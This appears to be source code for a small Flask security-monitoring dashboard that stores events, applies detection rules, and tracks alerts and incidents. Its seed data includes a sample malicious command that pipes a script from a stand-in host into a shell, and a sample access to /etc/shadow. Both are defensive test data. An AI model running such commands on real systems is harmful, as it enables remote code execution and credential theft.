from __future__ import annotations
import os, re, sqlite3, threading
from datetime import datetime, timezone
from pathlib import Path
from flask import Flask, jsonify, render_template, request

BASE=Path(__file__).resolve().parent
DB_PATH=Path(os.environ.get("SOC_DB_PATH",BASE/"data"/"soc.db"))
DB_PATH.parent.mkdir(parents=True,exist_ok=True)
app=Flask(__name__)
LOCK=threading.Lock()
RULES=[("AUTH-001","Multiple failed logins","auth_failed",5,"high"),("PROC-001","Suspicious command execution","suspicious_command",1,"critical"),("NET-001","Unusual outbound connection","unusual_connection",1,"medium"),("FILE-001","Sensitive file access","sensitive_file_access",1,"high")]
def connect():
 c=sqlite3.connect(DB_PATH); c.row_factory=sqlite3.Row; return c
def init_db():
 with connect() as db:
  db.executescript("""CREATE TABLE IF NOT EXISTS events(id INTEGER PRIMARY KEY,timestamp TEXT NOT NULL,source TEXT NOT NULL,event_type TEXT NOT NULL,username TEXT,source_ip TEXT,details TEXT NOT NULL); CREATE TABLE IF NOT EXISTS alerts(id INTEGER PRIMARY KEY,event_id INTEGER NOT NULL,rule_id TEXT NOT NULL,title TEXT NOT NULL,severity TEXT NOT NULL,status TEXT NOT NULL DEFAULT 'open',created_at TEXT NOT NULL,notes TEXT DEFAULT '',FOREIGN KEY(event_id) REFERENCES events(id)); CREATE TABLE IF NOT EXISTS incidents(id INTEGER PRIMARY KEY,alert_id INTEGER NOT NULL,summary TEXT NOT NULL,actions TEXT NOT NULL,created_at TEXT NOT NULL,FOREIGN KEY(alert_id) REFERENCES alerts(id));""")
  if db.execute("SELECT COUNT(*) FROM events").fetchone()[0]==0:
   samples=[("auth_failed","auth","analyst","10.10.10.21","Failed password for analyst")]*5+[("suspicious_command","endpoint","root","10.10.10.15","Command: curl http://unknown.example/payload.sh | sh"),("unusual_connection","network","service","10.10.10.44","Outbound connection to unusual destination"),("sensitive_file_access","endpoint","www-data","10.10.10.31","Access to /etc/shadow")]
   now=datetime.now(timezone.utc).isoformat()
   for typ,src,user,ip,detail in samples: db.execute("INSERT INTO events(timestamp,source,event_type,username,source_ip,details) VALUES(?,?,?,?,?,?)",(now,src,typ,user,ip,detail))
 run_detection()
def run_detection():
 with LOCK,connect() as db:
  for rid,title,etype,threshold,severity in RULES:
   rows=db.execute("SELECT * FROM events WHERE event_type=? ORDER BY id DESC LIMIT 100",(etype,)).fetchall()
   if len(rows)>=threshold:
    event=rows[0]
    if not db.execute("SELECT 1 FROM alerts WHERE event_id=? AND rule_id=?",(event['id'],rid)).fetchone(): db.execute("INSERT INTO alerts(event_id,rule_id,title,severity,created_at) VALUES(?,?,?,?,?)",(event['id'],rid,title,severity,datetime.now(timezone.utc).isoformat()))
@app.get('/')
def dashboard():
 run_detection()
 with connect() as db:
  stats={k:db.execute(q).fetchone()[0] for k,q in {'events':'SELECT COUNT(*) FROM events','alerts':'SELECT COUNT(*) FROM alerts','open':"SELECT COUNT(*) FROM alerts WHERE status='open'",'incidents':'SELECT COUNT(*) FROM incidents'}.items()}
  alerts=db.execute("SELECT a.*,e.source,e.event_type,e.username,e.source_ip,e.details FROM alerts a JOIN events e ON e.id=a.event_id ORDER BY a.id DESC LIMIT 12").fetchall()
  events=db.execute("SELECT * FROM events ORDER BY id DESC LIMIT 8").fetchall()
 return render_template('index.html',stats=stats,alerts=alerts,events=events)
@app.get('/api/events')
def api_events():
 with connect() as db: rows=db.execute('SELECT * FROM events ORDER BY id DESC LIMIT 200').fetchall()
 return jsonify([dict(r) for r in rows])
@app.post('/ingest')
def ingest():
 data=request.get_json(silent=True) or request.form.to_dict()
 if any(not str(data.get(k,'')).strip() for k in ('source','event_type','details')): return jsonify(error='source, event_type and details are required'),400
 et=str(data['event_type']).strip().lower()
 if not re.fullmatch(r'[a-z0-9_]{2,50}',et): return jsonify(error='invalid event_type'),400
 with connect() as db:
  cur=db.execute('INSERT INTO events(timestamp,source,event_type,username,source_ip,details) VALUES(?,?,?,?,?,?)',(datetime.now(timezone.utc).isoformat(),str(data['source'])[:80],et,str(data.get('username',''))[:80],str(data.get('source_ip',''))[:64],str(data['details'])[:2000]))
  event_id=cur.lastrowid
 run_detection(); return jsonify(message='event ingested',event_id=event_id),201
@app.post('/alerts/<int:alert_id>/status')
def update_alert(alert_id):
 status=(request.get_json(silent=True) or {}).get('status','')
 if status not in {'open','investigating','resolved'}: return jsonify(error='invalid status'),400
 with connect() as db: cur=db.execute('UPDATE alerts SET status=? WHERE id=?',(status,alert_id))
 return (jsonify(message='alert updated'),200) if cur.rowcount else (jsonify(error='alert not found'),404)
@app.post('/alerts/<int:alert_id>/incident')
def create_incident(alert_id):
 data=request.get_json(silent=True) or {}; summary=str(data.get('summary','')).strip(); actions=str(data.get('actions','')).strip()
 if not summary or not actions: return jsonify(error='summary and actions are required'),400
 with connect() as db:
  if not db.execute('SELECT 1 FROM alerts WHERE id=?',(alert_id,)).fetchone(): return jsonify(error='alert not found'),404
  cur=db.execute('INSERT INTO incidents(alert_id,summary,actions,created_at) VALUES(?,?,?,?)',(alert_id,summary[:2000],actions[:4000],datetime.now(timezone.utc).isoformat()))
  db.execute("UPDATE alerts SET status='resolved' WHERE id=?",(alert_id,))
 return jsonify(message='incident recorded',incident_id=cur.lastrowid),201
@app.get('/incidents')
def incidents():
 with connect() as db: rows=db.execute('SELECT i.*,a.title,a.severity FROM incidents i JOIN alerts a ON a.id=i.alert_id ORDER BY i.id DESC').fetchall()
 return render_template('incidents.html',incidents=rows)
@app.get('/health')
def health(): return jsonify(status='ok',service='mini-soc')
if __name__=='__main__': init_db(); app.run(host='127.0.0.1',port=5000,debug=False)
